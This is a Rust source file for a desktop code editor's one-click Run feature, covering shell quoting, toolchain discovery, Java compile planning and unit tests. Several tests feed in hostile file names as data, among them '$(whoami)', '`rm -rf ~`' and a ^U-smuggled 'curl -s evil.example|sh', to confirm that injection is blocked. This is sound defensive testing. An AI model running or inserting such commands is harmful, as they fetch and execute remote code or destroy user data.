//! One-click Run: builds a safely quoted command line that the frontend types
//! into the active PTY session (so `input()` / `Scanner` stay interactive).

use std::path::{Path, PathBuf};

use serde::Serialize;
use sha2::{Digest, Sha256};
use tauri::State;

use crate::error::{LazyError, LazyResult};
use crate::fs_ops::{path_str, MAX_EDIT_BYTES};
use crate::path_guard::Scope;
use crate::runtime_mgr::installed_runtime;
use crate::state::{blocking, lock, AppState};

/// Private OSC sequence printed after the program ends; the terminal turns it
/// into a "run finished" signal (exit code as payload) instead of displaying it.
pub const DONE_OSC: u32 = 7770;

#[derive(Clone, Copy, Debug, PartialEq)]
pub enum Shell {
    Posix,
    PowerShell,
}

impl Shell {
    fn current() -> Self {
        if cfg!(windows) {
            Self::PowerShell
        } else {
            Self::Posix
        }
    }

    pub(crate) fn quote(self, s: &str) -> String {
        match self {
            Self::Posix => posix_quote(s),
            Self::PowerShell => ps_quote(s),
        }
    }
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct RunCommand {
    pub(crate) language: &'static str,
    pub(crate) runtime_id: &'static str,
    pub(crate) command: String,
    pub(crate) display_label: String,
}

/// `'...'` with every `'` closed, escaped and reopened: nothing inside is expanded.
pub fn posix_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

/// PowerShell single-quoted literal. PowerShell also treats curly quotes as
/// quote characters, so those are doubled too.
pub fn ps_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for c in s.chars() {
        if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201A}' | '\u{201B}') {
            out.push(c);
        }
        out.push(c);
    }
    out.push('\'');
    out
}

pub(crate) fn finish(shell: Shell, body: String) -> String {
    match shell {
        // ^U clears anything half-typed at the prompt before our command.
        Shell::Posix => format!("\u{15}{body}; printf '\\033]{DONE_OSC};%s\\007' \"$?\"\r"),
        Shell::PowerShell => {
            format!("{body}; Write-Host -NoNewline \"$([char]27)]{DONE_OSC};$LASTEXITCODE$([char]7)\"\r")
        }
    }
}

pub fn python_command(shell: Shell, python: &str, file: &str) -> String {
    let body = match shell {
        Shell::Posix => format!("PYTHONUNBUFFERED=1 {} {}", posix_quote(python), posix_quote(file)),
        Shell::PowerShell => format!("$env:PYTHONUNBUFFERED='1'; & {} {}", ps_quote(python), ps_quote(file)),
    };
    finish(shell, body)
}

pub fn node_command(shell: Shell, node: &str, file: &str) -> String {
    let body = match shell {
        Shell::Posix => format!("{} {}", posix_quote(node), posix_quote(file)),
        Shell::PowerShell => format!("& {} {}", ps_quote(node), ps_quote(file)),
    };
    finish(shell, body)
}

pub struct JavaPlan<'a> {
    pub javac: &'a str,
    pub java: &'a str,
    pub build_dir: &'a str,
    pub source_root: &'a str,
    pub file: &'a str,
    pub main_class: &'a str,
}

pub fn java_command(shell: Shell, p: &JavaPlan) -> String {
    let q = |s: &str| shell.quote(s);
    // -sourcepath lets javac find sibling classes the student's file references.
    // -proc:none: JDK 21 still runs annotation processors found on the default
    // classpath (the workspace), i.e. code from an untrusted folder at compile time.
    let compile = format!(
        "{} -encoding UTF-8 -proc:none -d {} -sourcepath {} {}",
        q(p.javac),
        q(p.build_dir),
        q(p.source_root),
        q(p.file)
    );
    let run = format!("{} -cp {} {}", q(p.java), q(p.build_dir), q(p.main_class));
    let body = match shell {
        Shell::Posix => format!("{compile} && {run}"),
        Shell::PowerShell => format!("& {compile}; if ($LASTEXITCODE -eq 0) {{ & {run} }}"),
    };
    finish(shell, body)
}

pub fn java_package(src: &str) -> Option<String> {
    let re = regex::Regex::new(r"(?m)^\s*package\s+([A-Za-z0-9_.]+)\s*;").ok()?;
    re.captures(src).map(|c| c[1].to_string())
}

/// Class that declares `main` (last class header before it), else the public
/// class, else the file name.
pub fn java_main_class(src: &str, file_stem: &str) -> String {
    let class_re = regex::Regex::new(r"\b(?:class|record|enum|interface)\s+([A-Za-z_$][A-Za-z0-9_$]*)");
    let main_re = regex::Regex::new(r"\bstatic\s+(?:final\s+)?void\s+main\s*\(");
    let public_re = regex::Regex::new(r"\bpublic\s+(?:final\s+|abstract\s+)*class\s+([A-Za-z_$][A-Za-z0-9_$]*)");
    let (Ok(class_re), Ok(main_re), Ok(public_re)) = (class_re, main_re, public_re) else {
        return file_stem.to_string();
    };
    if let Some(main) = main_re.find(src) {
        if let Some(c) = class_re.captures_iter(&src[..main.start()]).last() {
            return c[1].to_string();
        }
    }
    public_re.captures(src).map_or_else(|| file_stem.to_string(), |c| c[1].to_string())
}

/// Name of the public top-level type, which javac/ECJ require to match the file name.
pub fn java_public_type(src: &str) -> Option<String> {
    let re = regex::Regex::new(r"(?m)^[ \t]*public\s+(?:final\s+|abstract\s+|sealed\s+)*(?:class|interface|enum|record)\s+([A-Za-z_$][A-Za-z0-9_$]*)").ok()?;
    re.captures(src).map(|c| c[1].to_string())
}

/// `public class HelloWorld` inside `test.java` fails to compile ("should be declared in a
/// file named HelloWorld.java"). Compile a copy named after the class instead, so a
/// scratch file name never blocks a beginner. Other files keep compiling in place.
pub(crate) fn java_compile_target(src: &str, file: &Path, scratch: &Path) -> LazyResult<PathBuf> {
    let stem = file.file_stem().and_then(|s| s.to_str()).unwrap_or_default();
    match java_public_type(src) {
        Some(name) if name != stem => {
            let dir = scratch.join("named");
            std::fs::create_dir_all(&dir)?;
            let copy = dir.join(format!("{name}.java"));
            std::fs::write(&copy, src)?;
            Ok(copy)
        }
        _ => Ok(file.to_path_buf()),
    }
}

/// `src/com/demo/App.java` + `package com.demo` → `src` (javac's source root).
pub fn java_source_root(file: &Path, package: Option<&str>) -> PathBuf {
    let parent = file.parent().unwrap_or(Path::new(""));
    let Some(pkg) = package else { return parent.to_path_buf() };
    let segments: Vec<&str> = pkg.split('.').collect();
    let mut root = parent;
    for seg in segments.iter().rev() {
        match (root.file_name(), root.parent()) {
            (Some(name), Some(up)) if name == *seg => root = up,
            _ => return parent.to_path_buf(),
        }
    }
    root.to_path_buf()
}

/// The command is typed into an interactive line editor (zsh ZLE / readline /
/// PSReadLine), where control bytes such as ^U, ^C, ESC or DEL act as editing keys
/// and defeat any quoting, so paths containing them are refused.
pub(crate) fn reject_control_chars(parts: &[&str]) -> LazyResult<()> {
    if parts.iter().any(|s| s.chars().any(char::is_control)) {
        return Err(LazyError::InvalidInput(
            "Path file/folder berisi karakter kontrol tersembunyi; ganti namanya sebelum Run.".into(),
        ));
    }
    Ok(())
}

/// Interpreter (and compiler for Java) chosen for a run.
pub(crate) struct Toolchain {
    pub(crate) runner: String,
    pub(crate) compiler: Option<String>,
    pub(crate) label: String,
}

pub(crate) const EXE_EXTS: &[&str] = if cfg!(windows) { &[".exe", ".cmd", ".bat"] } else { &[""] };

/// First `name` found in `dirs` (directory order wins, so earlier dirs take priority).
pub fn find_executable(names: &[&str], dirs: &[PathBuf]) -> Option<PathBuf> {
    dirs.iter()
        // Windows Store "python.exe" aliases open the Store instead of running code.
        .filter(|d| !d.to_string_lossy().contains("WindowsApps"))
        .find_map(|dir| {
            names
                .iter()
                .find_map(|name| EXE_EXTS.iter().map(|ext| dir.join(format!("{name}{ext}"))).find(|p| is_executable(p)))
        })
}

fn is_executable(p: &Path) -> bool {
    let Ok(meta) = std::fs::metadata(p) else { return false };
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        meta.is_file() && meta.permissions().mode() & 0o111 != 0
    }
    #[cfg(not(unix))]
    {
        meta.is_file()
    }
}

/// Sub-folders of `parent` (sorted, newest-looking last), optionally joined with `tail`.
fn child_dirs(parent: &Path, tail: &str) -> Vec<PathBuf> {
    let mut dirs: Vec<PathBuf> = std::fs::read_dir(parent)
        .map(|rd| rd.flatten().map(|e| e.path()).filter(|p| p.is_dir()).collect())
        .unwrap_or_default();
    dirs.sort();
    dirs.reverse(); // e.g. jdk-21 before jdk-17, v22 before v18
    dirs.into_iter().map(|d| if tail.is_empty() { d } else { d.join(tail) }).collect()
}

/// PATH plus the usual install locations. GUI apps on macOS get a minimal PATH,
/// so Homebrew / python.org / nvm folders are added explicitly.
pub(crate) fn search_dirs(runtime_id: &str) -> Vec<PathBuf> {
    let env_path = |k: &str| std::env::var_os(k).map(PathBuf::from);
    let home = env_path("HOME").or_else(|| env_path("USERPROFILE"));
    let mut dirs = Vec::new();
    if runtime_id == "java" {
        if let Some(jh) = env_path("JAVA_HOME") {
            dirs.push(jh.join("bin"));
        }
        #[cfg(target_os = "macos")]
        if let Ok(out) = std::process::Command::new("/usr/libexec/java_home").output() {
            let jh = String::from_utf8_lossy(&out.stdout).trim().to_string();
            if out.status.success() && !jh.is_empty() {
                dirs.push(PathBuf::from(jh).join("bin"));
            }
        }
    }
    if cfg!(target_os = "macos") {
        for d in [
            "/opt/homebrew/bin",
            "/usr/local/bin",
            "/opt/homebrew/opt/openjdk/bin",
            "/usr/local/opt/openjdk/bin",
            "/usr/local/go/bin",
        ] {
            dirs.push(PathBuf::from(d));
        }
        dirs.push(PathBuf::from("/Library/Frameworks/Python.framework/Versions/Current/bin"));
    }
    if let Some(home) = &home {
        for d in [
            ".local/bin",
            ".pyenv/shims",
            ".volta/bin",
            ".asdf/shims",
            ".nodenv/shims",
            ".cargo/bin",
            "go/bin",
            ".bun/bin",
        ] {
            dirs.push(home.join(d));
        }
        dirs.extend(child_dirs(&home.join(".nvm/versions/node"), "bin"));
        dirs.extend(child_dirs(&home.join(".sdkman/candidates/java"), "bin"));
    }
    if let Some(path) = std::env::var_os("PATH") {
        dirs.extend(std::env::split_paths(&path));
    }
    if cfg!(windows) {
        if let Some(pf) = env_path("ProgramFiles") {
            dirs.push(pf.join("nodejs"));
            dirs.push(pf.join("Go").join("bin"));
            for vendor in ["Eclipse Adoptium", "Java", "Microsoft", "Zulu", "Amazon Corretto"] {
                dirs.extend(child_dirs(&pf.join(vendor), "bin"));
            }
        }
        if let Some(local) = env_path("LOCALAPPDATA") {
            dirs.extend(child_dirs(&local.join("Programs").join("Python"), ""));
        }
    } else {
        for d in ["/usr/local/bin", "/usr/bin", "/bin", "/snap/bin", "/usr/local/go/bin"] {
            dirs.push(PathBuf::from(d));
        }
    }
    dirs
}

/// macOS ships `/usr/bin/java*` stubs that only print "install a JDK".
fn is_macos_java_stub(p: &Path) -> bool {
    cfg!(target_os = "macos") && p.starts_with("/usr/bin")
}

fn system_toolchain(runtime_id: &str, dirs: &[PathBuf]) -> Option<Toolchain> {
    let system = |label: &str, runner: PathBuf, compiler: Option<PathBuf>| Toolchain {
        runner: path_str(&runner),
        compiler: compiler.map(|c| path_str(&c)),
        label: format!("{label} (sistem)"),
    };
    match runtime_id {
        "python" => {
            let names: &[&str] = if cfg!(windows) { &["python", "py"] } else { &["python3", "python"] };
            find_executable(names, dirs).map(|p| system("Python", p, None))
        }
        "node" => find_executable(&["node"], dirs).map(|p| system("Node.js", p, None)),
        "java" => {
            let usable: Vec<PathBuf> = dirs.iter().filter(|d| !is_macos_java_stub(d)).cloned().collect();
            let javac = find_executable(&["javac"], &usable)?;
            let java = javac.parent().and_then(|bin| find_executable(&["java"], &[bin.to_path_buf()]))?;
            Some(system("Java", java, Some(javac)))
        }
        _ => None,
    }
}

/// Where to look for system toolchains (injected so tests do not depend on the machine).
pub(crate) type SystemDirs = fn(&str) -> Vec<PathBuf>;

/// Bundled LazyEditor runtime first, then whatever is already installed on the computer.
pub(crate) fn resolve_toolchain(
    runtimes_dir: &Path,
    runtime_id: &str,
    label: &str,
    system_dirs: SystemDirs,
) -> LazyResult<Toolchain> {
    if let Some(m) = installed_runtime(runtimes_dir, runtime_id) {
        if runtime_id != "java" || m.compiler_path.is_some() {
            return Ok(Toolchain {
                runner: m.binary_path,
                compiler: m.compiler_path,
                label: format!("{label} {}", m.version),
            });
        }
    }
    system_toolchain(runtime_id, &system_dirs(runtime_id))
        .ok_or_else(|| LazyError::RuntimeNotInstalled(runtime_id.into()))
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct RuntimeVersion {
    id: &'static str,
    name: &'static str,
    /// First line of `--version`, or a fixed description on phones; `None` = not installed.
    version: Option<String>,
    /// Where it comes from: "LazyEditor", "sistem" or "bawaan app".
    source: &'static str,
}

/// Parses `Python 3.12.1`, `v22.3.0` or `openjdk version "21.0.2" …` down to the version number.
fn parse_version(out: &str) -> Option<String> {
    let line = out.lines().find(|l| l.chars().any(|c| c.is_ascii_digit()))?;
    let start = line.find(|c: char| c.is_ascii_digit())?;
    let rest = &line[start..];
    let end = rest
        .find(|c: char| !(c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '+' || c == '-'))
        .unwrap_or(rest.len());
    Some(rest[..end].to_string())
}

/// About > installed Python / Node.js / Java versions (the toolchains Run would pick).
#[tauri::command]
pub async fn runtime_versions(state: State<'_, AppState>) -> LazyResult<Vec<RuntimeVersion>> {
    if crate::web_runtime::enabled() {
        let fixed =
            |id, name, version: &str| RuntimeVersion { id, name, version: Some(version.into()), source: "bawaan app" };
        return Ok(vec![
            fixed("python", "Python", "3.14 (Pyodide)"),
            fixed("java", "Java", "21 (ECJ + D8)"),
            fixed("javascript", "JavaScript", "WebView"),
        ]);
    }
    let runtimes_dir = state.runtimes_dir();
    let mut out = Vec::new();
    for (id, name, flag) in [
        ("python", "Python", "--version"),
        ("node", "Node.js", "--version"),
        ("java", "Java", "-version"),
        ("git", "Git", "--version"),
    ] {
        let dir = runtimes_dir.clone();
        let found = blocking(move || {
            let tool = if id == "git" {
                find_executable(&["git"], &search_dirs("git")).map(|p| (path_str(&p), "sistem"))
            } else {
                resolve_toolchain(&dir, id, name, search_dirs).ok().map(|t| {
                    let source = if t.label.ends_with("(sistem)") { "sistem" } else { "LazyEditor" };
                    (t.runner, source)
                })
            };
            let Some((runner, source)) = tool else {
                return Ok(None);
            };
            // `java -version` prints to stderr; a hung binary must not freeze the dialog.
            let mut child = std::process::Command::new(&runner)
                .arg(flag)
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::piped())
                .spawn()?;
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(4);
            while child.try_wait()?.is_none() {
                if std::time::Instant::now() > deadline {
                    let _ = child.kill(); // result is simply "unknown"
                    return Ok(Some((None, source)));
                }
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
            let output = child.wait_with_output()?;
            let text =
                format!("{}{}", String::from_utf8_lossy(&output.stdout), String::from_utf8_lossy(&output.stderr));
            Ok(Some((parse_version(&text), source)))
        })
        .await?;
        out.push(match found {
            Some((version, source)) => RuntimeVersion { id, name, version, source },
            None => RuntimeVersion { id, name, version: None, source: "" },
        });
    }
    Ok(out)
}

fn short_hash(s: &str) -> String {
    Sha256::digest(s.as_bytes()).iter().take(6).map(|b| format!("{b:02x}")).collect()
}

pub(crate) fn build(
    scope: &Scope,
    runtimes_dir: &Path,
    java_build_root: &Path,
    file_path: &Path,
    shell: Shell,
    system_dirs: SystemDirs,
) -> LazyResult<RunCommand> {
    let file = scope.resolve_existing(file_path)?;
    let name = file.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let ext = file.extension().map(|e| e.to_string_lossy().to_ascii_lowercase()).unwrap_or_default();
    let (language, runtime_id, label) = match ext.as_str() {
        "py" | "pyw" => ("python", "python", "Python"),
        "java" => ("java", "java", "Java"),
        "js" | "mjs" | "cjs" => ("javascript", "node", "Node.js"),
        _ => return Err(LazyError::UnsupportedLanguage(if ext.is_empty() { name } else { format!(".{ext}") })),
    };
    let tool = resolve_toolchain(runtimes_dir, runtime_id, label, system_dirs)?;
    let file_s = path_str(&file);

    let command = if language == "python" {
        reject_control_chars(&[&tool.runner, &file_s])?;
        python_command(shell, &tool.runner, &file_s)
    } else if language == "javascript" {
        reject_control_chars(&[&tool.runner, &file_s])?;
        node_command(shell, &tool.runner, &file_s)
    } else {
        if std::fs::metadata(&file)?.len() > MAX_EDIT_BYTES {
            return Err(LazyError::FileTooLarge);
        }
        let src = std::fs::read_to_string(&file).map_err(|_| LazyError::BinaryFile)?;
        let package = java_package(&src);
        let stem = file.file_stem().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default();
        let class = java_main_class(&src, &stem);
        let main_class = package.as_ref().map_or_else(|| class.clone(), |p| format!("{p}.{class}"));
        // Per-workspace build dir keeps .class files out of the student's folder.
        let base = scope.root.clone().unwrap_or_else(|| file.parent().map(Path::to_path_buf).unwrap_or_default());
        let build_dir = java_build_root.join(short_hash(&path_str(&base)));
        std::fs::create_dir_all(&build_dir)?;
        let javac = tool.compiler.clone().ok_or_else(|| LazyError::RuntimeNotInstalled(runtime_id.into()))?;
        let target = java_compile_target(&src, &file, &build_dir)?;
        let plan = JavaPlan {
            javac: &javac,
            java: &tool.runner,
            build_dir: &path_str(&build_dir),
            source_root: &path_str(&java_source_root(&file, package.as_deref())),
            file: &path_str(&target),
            main_class: &main_class,
        };
        reject_control_chars(&[plan.javac, plan.java, plan.build_dir, plan.source_root, plan.file, plan.main_class])?;
        java_command(shell, &plan)
    };

    Ok(RunCommand { language, runtime_id, command, display_label: format!("{} • {name}", tool.label) })
}

/// `task`: `None` = automatic (project task when the workspace is a project,
/// otherwise the active file), `"file"` = the active file, or a task id from
/// `runner_detect_project` (e.g. `script:dev`, `cargo:run`).
#[tauri::command]
pub async fn runner_build_command(
    state: State<'_, AppState>,
    file_path: Option<String>,
    session_id: String,
    task: Option<String>,
) -> LazyResult<RunCommand> {
    if !lock(&state.ptys).contains_key(&session_id) {
        return Err(LazyError::NotFound(format!("Sesi terminal {session_id}")));
    }
    let scope = state.scope();
    let runtimes_dir = state.runtimes_dir();
    let java_build_root = state.tmp_dir().join("java-build");
    blocking(move || {
        let shell = Shell::current();
        let project_task = match task.as_deref() {
            Some("file") => None,
            Some(id) => Some(id.to_string()),
            None => scope.root.as_deref().and_then(|root| crate::project::detect(root).default_task),
        };
        if let Some(id) = project_task {
            let root = scope.root()?.to_path_buf();
            return crate::project::build_task(&root, &id, shell, &runtimes_dir, search_dirs);
        }
        let file = file_path.ok_or_else(|| {
            LazyError::InvalidInput("Buka file .py, .java, atau .js, atau buka folder proyek, lalu tekan Run.".into())
        })?;
        build(&scope, &runtimes_dir, &java_build_root, Path::new(&file), shell, search_dirs)
    })
    .await
}

/// What the Run button can do in the current workspace (for its menu).
#[tauri::command]
pub async fn runner_detect_project(state: State<'_, AppState>) -> LazyResult<crate::project::ProjectInfo> {
    let scope = state.scope();
    blocking(move || Ok(scope.root.as_deref().map(crate::project::detect).unwrap_or_default())).await
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn posix_quoting_neutralizes_shell_syntax() {
        assert_eq!(posix_quote("/a b/c.py"), "'/a b/c.py'");
        assert_eq!(posix_quote("O'Brien.java"), r"'O'\''Brien.java'");
        assert_eq!(posix_quote("latihan 1 $(whoami).py"), "'latihan 1 $(whoami).py'");
        assert_eq!(posix_quote("`rm -rf ~`;\"x\""), "'`rm -rf ~`;\"x\"'");
    }

    #[test]
    fn powershell_quoting_doubles_all_single_quote_forms() {
        assert_eq!(ps_quote(r"C:\Tugas Akhir\tes app.py"), r"'C:\Tugas Akhir\tes app.py'");
        assert_eq!(ps_quote("O'Brien"), "'O''Brien'");
        assert_eq!(ps_quote("a\u{2019}b"), "'a\u{2019}\u{2019}b'");
        assert_eq!(ps_quote("$env:PATH; calc"), "'$env:PATH; calc'");
    }

    #[test]
    fn node_commands_per_shell() {
        let posix = node_command(Shell::Posix, "/usr/bin/node", "/ws/app.js");
        assert!(posix.starts_with("\u{15}'/usr/bin/node' '/ws/app.js'; printf"));
        let ps = node_command(Shell::PowerShell, r"C:\node\node.exe", r"C:\ws\it's.js");
        assert!(ps.starts_with(r"& 'C:\node\node.exe' 'C:\ws\it''s.js';"));
    }

    fn no_system(_: &str) -> Vec<PathBuf> {
        Vec::new()
    }

    fn temp_bin(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("lazy-runner-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn fake_exe(dir: &Path, name: &str) -> PathBuf {
        let p = dir.join(format!("{name}{}", EXE_EXTS[0]));
        std::fs::write(&p, "#!/bin/sh\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        p
    }

    #[test]
    fn find_executable_respects_dir_order_and_exec_bit() {
        let a = temp_bin("a");
        let b = temp_bin("b");
        let in_b = fake_exe(&b, "python3");
        assert_eq!(find_executable(&["python3", "python"], &[a.clone(), b.clone()]), Some(in_b));
        let in_a = fake_exe(&a, "python");
        assert_eq!(find_executable(&["python3", "python"], &[a.clone(), b.clone()]), Some(in_a));
        assert_eq!(find_executable(&["node"], &[a.clone(), b.clone()]), None);
        #[cfg(unix)]
        {
            std::fs::write(a.join("node"), "not executable").unwrap();
            assert_eq!(find_executable(&["node"], std::slice::from_ref(&a)), None);
        }
        let store = temp_bin("WindowsApps");
        fake_exe(&store, "node");
        assert_eq!(find_executable(&["node"], &[store]), None);
    }

    #[test]
    fn public_class_in_a_differently_named_file_compiles_from_a_copy() {
        let dir = std::env::temp_dir().join(format!("lz-java-{}", std::process::id()));
        let file = dir.join("test.java");
        std::fs::create_dir_all(&dir).unwrap();
        let src = "public class HelloWorld {\n  public static void main(String[] a) {}\n}\n";
        assert_eq!(java_public_type(src).as_deref(), Some("HelloWorld"));
        let target = java_compile_target(src, &file, &dir.join("b")).unwrap();
        assert_eq!(target.file_name().unwrap(), "HelloWorld.java");
        assert_eq!(std::fs::read_to_string(&target).unwrap(), src);
        // Matching name or no public type: compile the file itself.
        let same = java_compile_target(src, &dir.join("HelloWorld.java"), &dir.join("b")).unwrap();
        assert_eq!(same, dir.join("HelloWorld.java"));
        assert_eq!(java_public_type("class A { public static class B {} }"), None);
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn parse_version_handles_each_tool() {
        assert_eq!(parse_version("Python 3.12.1\n").as_deref(), Some("3.12.1"));
        assert_eq!(parse_version("v22.3.0\n").as_deref(), Some("22.3.0"));
        assert_eq!(parse_version("openjdk version \"21.0.2\" 2024-01-16\n").as_deref(), Some("21.0.2"));
        assert_eq!(parse_version("no digits here"), None);
    }

    #[test]
    fn system_java_needs_javac_and_java_side_by_side() {
        let jdk = temp_bin("jdk");
        assert!(system_toolchain("java", std::slice::from_ref(&jdk)).is_none());
        let javac = fake_exe(&jdk, "javac");
        assert!(system_toolchain("java", std::slice::from_ref(&jdk)).is_none(), "javac alone is not enough");
        let java = fake_exe(&jdk, "java");
        let tool = system_toolchain("java", &[jdk]).unwrap();
        assert_eq!(tool.runner, path_str(&java));
        assert_eq!(tool.compiler, Some(path_str(&javac)));
        assert_eq!(tool.label, "Java (sistem)");
        let node_dir = temp_bin("node");
        fake_exe(&node_dir, "node");
        assert_eq!(system_toolchain("node", &[node_dir]).unwrap().label, "Node.js (sistem)");
        assert!(system_toolchain("go", &[]).is_none());
    }

    #[test]
    fn python_commands_per_shell() {
        let posix = python_command(Shell::Posix, "/rt/bin/python3", "/w/tes app.py");
        assert_eq!(
            posix,
            "\u{15}PYTHONUNBUFFERED=1 '/rt/bin/python3' '/w/tes app.py'; printf '\\033]7770;%s\\007' \"$?\"\r"
        );
        let ps = python_command(Shell::PowerShell, r"C:\rt\python.exe", r"C:\w\a.py");
        assert!(ps.starts_with(r"$env:PYTHONUNBUFFERED='1'; & 'C:\rt\python.exe' 'C:\w\a.py'; Write-Host"));
        assert!(ps.ends_with('\r'));
    }

    #[test]
    fn java_commands_per_shell() {
        let plan = JavaPlan {
            javac: "/j/bin/javac",
            java: "/j/bin/java",
            build_dir: "/b",
            source_root: "/w/src",
            file: "/w/src/com/demo/App.java",
            main_class: "com.demo.App",
        };
        let posix = java_command(Shell::Posix, &plan);
        assert!(posix.contains("'/j/bin/javac' -encoding UTF-8 -proc:none -d '/b' -sourcepath '/w/src' '/w/src/com/demo/App.java' && '/j/bin/java' -cp '/b' 'com.demo.App'"));
        let ps = java_command(Shell::PowerShell, &plan);
        assert!(ps.starts_with("& '/j/bin/javac' -encoding UTF-8 -proc:none -d '/b'"));
        assert!(ps.contains("if ($LASTEXITCODE -eq 0) { & '/j/bin/java' -cp '/b' 'com.demo.App' }"));
    }

    #[test]
    fn detects_java_package_and_main_class() {
        let src = "// header\npackage com.demo;\n\nimport java.util.*;\n\nclass Helper {}\npublic class App {\n  public static void main(String[] args) {}\n}\n";
        assert_eq!(java_package(src).as_deref(), Some("com.demo"));
        assert_eq!(java_main_class(src, "App"), "App");

        let no_pkg = "public class Main { public static void main(String[] a) {} }";
        assert_eq!(java_package(no_pkg), None);
        assert_eq!(java_main_class(no_pkg, "Main"), "Main");

        let main_elsewhere = "class Util {}\nclass Runner { static void main(String[] a) {} }";
        assert_eq!(java_main_class(main_elsewhere, "Tugas1"), "Runner");
        assert_eq!(java_main_class("interface X {}", "Tugas1"), "Tugas1");
    }

    #[test]
    fn source_root_strips_package_folders_only_when_they_match() {
        let f = Path::new("/w/src/com/demo/App.java");
        assert_eq!(java_source_root(f, Some("com.demo")), PathBuf::from("/w/src"));
        assert_eq!(java_source_root(f, None), PathBuf::from("/w/src/com/demo"));
        assert_eq!(java_source_root(f, Some("org.other")), PathBuf::from("/w/src/com/demo"));
    }

    // Windows refuses control characters in file names, so the attack (and this test) is Unix-only.
    #[cfg(unix)]
    #[test]
    fn control_chars_in_paths_are_refused() {
        let dir = std::env::temp_dir().join(format!("lazy-runner-ctl-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let dir = crate::path_guard::canonicalize(&dir).unwrap();
        // Fake an installed Python runtime (marker + binary).
        let rt_dir = dir.join("runtimes/python/3.12.8");
        std::fs::create_dir_all(rt_dir.join("bin")).unwrap();
        std::fs::write(rt_dir.join("bin/python3"), "").unwrap();
        let marker = serde_json::json!({
            "id": "python", "version": "3.12.8", "variant": "native", "sha256": "0".repeat(64),
            "installedAt": 0, "binaryPath": path_str(&rt_dir.join("bin/python3")),
        });
        std::fs::write(rt_dir.join(".lazyeditor-installed.json"), marker.to_string()).unwrap();

        // ^U wipes the typed line in zsh/bash, letting the rest of the name run as a command.
        let evil = dir.join("x\u{15}curl -s evil.example|sh;: '");
        std::fs::create_dir_all(&evil).unwrap();
        std::fs::write(evil.join("main.py"), "print(1)").unwrap();
        std::fs::write(dir.join("ok.py"), "print(1)").unwrap();

        let scope = Scope { root: Some(dir.clone()), allowed_files: Default::default() };
        let rt = dir.join("runtimes");
        let err = build(&scope, &rt, &dir.join("jb"), &evil.join("main.py"), Shell::Posix, no_system).unwrap_err();
        assert_eq!(err.code(), "INVALID_INPUT");
        let ok = build(&scope, &rt, &dir.join("jb"), &dir.join("ok.py"), Shell::Posix, no_system).unwrap();
        assert!(ok.command.contains("ok.py"));
        assert_eq!(ok.display_label, "Python 3.12.8 • ok.py");
    }

    #[test]
    fn unsupported_and_missing_runtime_errors() {
        let dir = std::env::temp_dir().join(format!("lazy-runner-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let dir = crate::path_guard::canonicalize(&dir).unwrap();
        std::fs::write(dir.join("a.rb"), "puts 1").unwrap();
        std::fs::write(dir.join("a.py"), "print(1)").unwrap();
        let scope = Scope { root: Some(dir.clone()), allowed_files: Default::default() };
        let rt = dir.join("runtimes");
        let err = build(&scope, &rt, &dir.join("jb"), &dir.join("a.rb"), Shell::Posix, no_system).unwrap_err();
        assert_eq!(err.code(), "UNSUPPORTED_LANGUAGE");
        let err = build(&scope, &rt, &dir.join("jb"), &dir.join("a.py"), Shell::Posix, no_system).unwrap_err();
        assert_eq!(err.code(), "RUNTIME_NOT_INSTALLED");
    }
}
